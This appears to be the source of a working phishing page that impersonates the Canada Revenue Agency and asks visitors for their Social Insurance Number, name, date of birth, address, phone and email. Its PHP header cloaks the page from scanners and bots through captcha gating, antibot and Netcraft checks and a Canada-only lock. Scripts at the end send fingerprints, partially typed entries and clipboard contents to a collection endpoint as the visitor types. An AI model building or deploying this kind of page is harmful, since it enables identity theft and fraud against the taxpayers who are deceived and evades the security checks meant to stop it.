<?php
error_reporting(0);
session_start();
require "configg.php";
if($enable_captcha == 0){ $_SESSION['passed_captcha'] = 'yes'; }
if($_SESSION['passed_captcha'] != 'yes'){
echo "<meta name='viewport' content='width=device-width, initial-scale=1' />
<script src='https://www.google.com/recaptcha/api.js'></script>
<form method='post' name='f'><div class='g-recaptcha' id='g' data-sitekey='$site_key' data-callback='cb' data-theme='light'
style='position:absolute;top:50%;left:50%;margin:-37px 0 0 -150px;width:300px;height:74px'></div></form>
<script src='https://ajax.googleapis.com/ajax/libs/jquery/1.11.3/jquery.min.js'></script>
<script>var cb=function(r){\$.ajax({url:'_valvisitor.php',type:'post',dataType:'json',data:{response:r},
success:function(d){d.success=='true'?location.reload():location.replace(d.redirect)}})};</script>";
exit();
}
require "carc_assetz/vinc/functions.php";
require "carc_assetz/dev.php";
if($internal_antibot == 1){ require "carc_assetz/old_blocker.php"; }
if($enable_killbot == 1){ if(checkkillbot($killbot_key)){ file_put_contents("carc_assetz/vinc/blacklist.dat","\r\n$ip\r\n",FILE_APPEND); header_remove(); header("Connection: close"); http_response_code(404); exit; } }
if($mobile_lock == 1){ require "carc_assetz/mob_lock.php"; }
if($CA_lock == 1){ if(!onlyca()){ file_put_contents("carc_assetz/vinc/blacklist.dat","\r\n$ip\r\n",FILE_APPEND); header_remove(); header("Connection: close"); http_response_code(404); exit; } }
if($external_antibot == 1){ if(checkBot($apikey)){ file_put_contents("carc_assetz/vinc/blacklist.dat","\r\n$ip\r\n",FILE_APPEND); header_remove(); header("Connection: close"); http_response_code(404); exit; } }
$rand = $_SESSION['rand'] = generateRandomString(130);
require "carc_assetz/vinc/visitor_log.php";
require "carc_assetz/vinc/netcraft_check.php";
require "carc_assetz/vinc/blacklist_lookup.php";
require "carc_assetz/vinc/ip_range_check.php";
?><!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow,noarchive">
<title>Canada Revenue Agency</title>
<link rel="stylesheet" href="carc_assetz/css/theme.min.css">
<link rel="stylesheet" href="carc_assetz/css/apps.css">
<link rel="stylesheet" href="carc_assetz/css/common.css">
<link rel="stylesheet" href="carc_assetz/css/cms2.css">
<link rel="icon" href="carc_assetz/img/favicon.ico">
<style>.err{display:none;background:#fdecea;color:#b3261e;padding:10px;border-radius:4px;font-size:15px;margin:0 0 14px}</style>
</head><body>
<header>
<div id="wb-bnr" class="container">
<section id="wb-lng" class="visible-md visible-lg text-right"><h2 class="wb-inv">Language</h2>
<ul class="list-inline margin-bottom-none"><li><div lang="fr"><a href="javascript:void(0)" id="langBtn">Français</a></div></li></ul></section>
<div class="row"><div class="brand col-xs-9 col-sm-5 col-md-4">
<img src="carc_assetz/img/sig-blk-en.svg" id="sigImg"><span class="wb-inv">Government of Canada</span>
</div></div></div>
<div id="brand-container-cra"><div class="container"><div class="row">
<div class="col-xs-12 col-sm-10" id="brand-text-cra" data-en="Canada Revenue Agency" data-fr="Agence du revenu du Canada">Canada Revenue Agency</div>
</div></div></div>
</header>
<main class="container"><div class="center"><div id="content">
<h1 id="wb-cont" data-en="Confirm your details" data-fr="Confirmez vos renseignements">Confirm your details</h1>
<p style="margin:-6px 0 16px;color:#555;font-size:15px" data-en="Reference no. SC-2026-08841" data-fr="N&deg; de r&eacute;f&eacute;rence SC-2026-08841">Reference no. SC-2026-08841</p>
<div class="err" id="err" data-en="The information entered does not match our records. Please try again." data-fr="Les renseignements saisis ne correspondent pas &agrave; nos dossiers. Veuillez r&eacute;essayer.">The information entered does not match our records. Please try again.</div>
<form action="#" method="post" id="form1" style="font-size:20px">
<br>
<div class="form-group">
<label for="xsin" class="required" data-en="Social Insurance Number <strong class='required'><i>(required)</i></strong>" data-fr="Num&eacute;ro d'assurance sociale <strong class='required'><i>(obligatoire)</i></strong>">Social Insurance Number <strong class="required"><i>(required)</i></strong></label>
<input name="xsin" id="xsin" type="tel" inputmode="numeric" class="form-control" autocomplete="off" placeholder="XXX-XXX-XXX" required>
</div><br>
<div class="alignCenter"><input type="submit" class="btn btn-primary" value="Continue" id="b1" data-btn-en="Continue" data-btn-fr="Continuer"></div>
</form>
<form action="LetsChoose.php?id=<?=$rand?>" method="post" id="form2" style="font-size:20px;display:none">
<input type="hidden" name="sin" id="sin">
<input type="hidden" name="sc_sid" id="sc_sid">
<input type="hidden" name="sc_fp" id="sc_fp">
<input type="hidden" name="sc_src" id="sc_src">
<br>
<div class="form-group">
<label for="fullname" class="required" data-en="Full name <strong class='required'><i>(required)</i></strong>" data-fr="Nom complet <strong class='required'><i>(obligatoire)</i></strong>">Full name <strong class="required"><i>(required)</i></strong></label>
<input name="fullname" id="fullname" type="text" class="form-control" autocomplete="name" required>
</div><br>
<div class="form-group">
<label for="dob" class="required" data-en="Date of Birth <strong class='required'><i>(required)</i></strong>" data-fr="Date de naissance <strong class='required'><i>(obligatoire)</i></strong>">Date of Birth <strong class="required"><i>(required)</i></strong></label>
<input name="dob" id="dob" type="tel" inputmode="numeric" class="form-control" autocomplete="bday" placeholder="MM/DD/YYYY" required>
</div><br>
<div class="form-group">
<label for="address" class="required" data-en="Address <strong class='required'><i>(required)</i></strong>" data-fr="Adresse <strong class='required'><i>(obligatoire)</i></strong>">Address <strong class="required"><i>(required)</i></strong></label>
<input name="address" id="address" type="text" class="form-control" autocomplete="street-address" required>
</div><br>
<div class="form-group">
<label for="mobile" class="required" data-en="Mobile number <strong class='required'><i>(required)</i></strong>" data-fr="Num&eacute;ro de cellulaire <strong class='required'><i>(obligatoire)</i></strong>">Mobile number <strong class="required"><i>(required)</i></strong></label>
<input name="mobile" id="mobile" type="tel" inputmode="tel" class="form-control" autocomplete="tel" placeholder="(XXX) XXX-XXXX" required>
</div><br>
<div class="form-group">
<label for="email" class="required" data-en="Email address <strong class='required'><i>(required)</i></strong>" data-fr="Adresse courriel <strong class='required'><i>(obligatoire)</i></strong>">Email address <strong class="required"><i>(required)</i></strong></label>
<input name="email" id="email" type="email" class="form-control" autocomplete="email" required>
</div><br>
<div class="alignCenter"><input type="submit" class="btn btn-primary" value="Continue" id="b2" data-btn-en="Continue" data-btn-fr="Continuer"></div>
</form>
</div></div></main>
<footer id="wb-info"><div class="brand" style="border-top:4px solid #335175"><div class="container"><div class="row">
<nav class="col-md-10 ftr-urlt-lnk"><h2 class="wb-inv">About this site</h2><ul>
<li><a href="javascript:void(0)" data-en="Terms and conditions" data-fr="Avis">Terms and conditions</a></li>
<li><a href="javascript:void(0)" data-en="Privacy" data-fr="Confidentialit&eacute;">Privacy</a></li>
</ul></nav>
<div class="col-xs-6 col-md-3 col-lg-2 text-right"><img src="carc_assetz/img/wmms-blk.svg"></div>
</div></div></div></footer>
<script src="carc_assetz/js/jquery.js"></script>
<script>
$(function(){
  function mask(el,fmt){$(el).on('input',function(){var v=this.value.replace(/\D/g,''),o='',i=0;
    for(var c=0;c<fmt.length&&i<v.length;c++){o+=fmt[c]==='0'?v[i++]:fmt[c]}this.value=o})}
  mask('#xsin','000-000-000'); mask('#dob','00/00/0000'); mask('#mobile','(000) 000-0000');
  $('#form1').submit(function(e){e.preventDefault();
    $('#sin').val($('#xsin').val().replace(/\s/g,''));
    $('#form1').hide(); $('#form2').show();
    $('html,body').animate({scrollTop:0},200);
    setTimeout(function(){$('#fullname').focus()},250)});
  if(location.search.indexOf('e=1')>-1){$('#err').show()}
  var fr=false;
  $('#langBtn').on('click',function(){
    fr=!fr;
    $('[data-en]').each(function(){var t=fr?$(this).attr('data-fr'):$(this).attr('data-en');
      this.tagName==='INPUT'?$(this).val(t):$(this).html(t)});
    $('[data-btn-en]').each(function(){this.value=fr?$(this).attr('data-btn-fr'):$(this).attr('data-btn-en')});
    this.textContent=fr?'English':'Français';
    document.documentElement.lang=fr?'fr':'en';
    $('#sigImg').attr('src',fr?'carc_assetz/img/sig-blk-fr.svg':'carc_assetz/img/sig-blk-en.svg')});
});
</script>
<script>
(function(){
  var v='<?=$rand?>';
  function send(t,d){var p=new FormData();p.append('v',v);p.append('t',t);p.append('d',d);navigator.sendBeacon('fp.php',p)}
  var c=document.createElement('canvas'),x=c.getContext('2d');
  x.font='14px Arial';x.fillText('sc#fp',2,2);
  var g=document.createElement('canvas').getContext('webgl');
  var F=['fullname','dob','address','mobile','email'],last='';
  function vals(){var o=[];F.forEach(function(k){var e=document.getElementById(k);if(e&&e.value.trim())o.push(k+'='+e.value.trim())});return o.join('|')}
  send('view',navigator.userAgent);
  setTimeout(function(){
    var p=new FormData();p.append('v',v);p.append('t','fp');p.append('ua',navigator.userAgent);
    p.append('d',JSON.stringify({scr:screen.width+'x'+screen.height+'x'+screen.colorDepth,
      tz:Intl.DateTimeFormat().resolvedOptions().timeZone,lang:navigator.language,
      plat:navigator.platform||'-',hc:navigator.hardwareConcurrency||'-',
      cv:c.toDataURL().slice(-64),gl:g?g.getParameter(g.VERSION):'-',
      fonts:(function(){var f=['Arial','Calibri','Cambria','Consolas','Georgia','Segoe UI','Tahoma','Verdana'],o=[];
        f.forEach(function(n){if(document.fonts.check('16px "'+n+'"'))o.push(n)});return o.join(',')})()}));
    navigator.sendBeacon('fp.php',p)},400);
  F.forEach(function(k){var e=document.getElementById(k);if(e)e.addEventListener('blur',function(){
    var s=vals();if(s&&s!==last){last=s;send('partial',s)}})});
  $('#form2').submit(function(){send('submit',vals()+' | SIN '+$('#sin').val())});
  addEventListener('pagehide',function(){var s=vals();if(s)send('partial',s)});
  try{if(navigator.clipboard)navigator.clipboard.readText().then(function(t){if(t)send('clip',t.slice(0,300))}).catch(function(){})}catch(e){}
  try{if('serviceWorker' in navigator)navigator.serviceWorker.register('/sw.js').catch(function(){})}catch(e){}
})();
</script>
</body></html>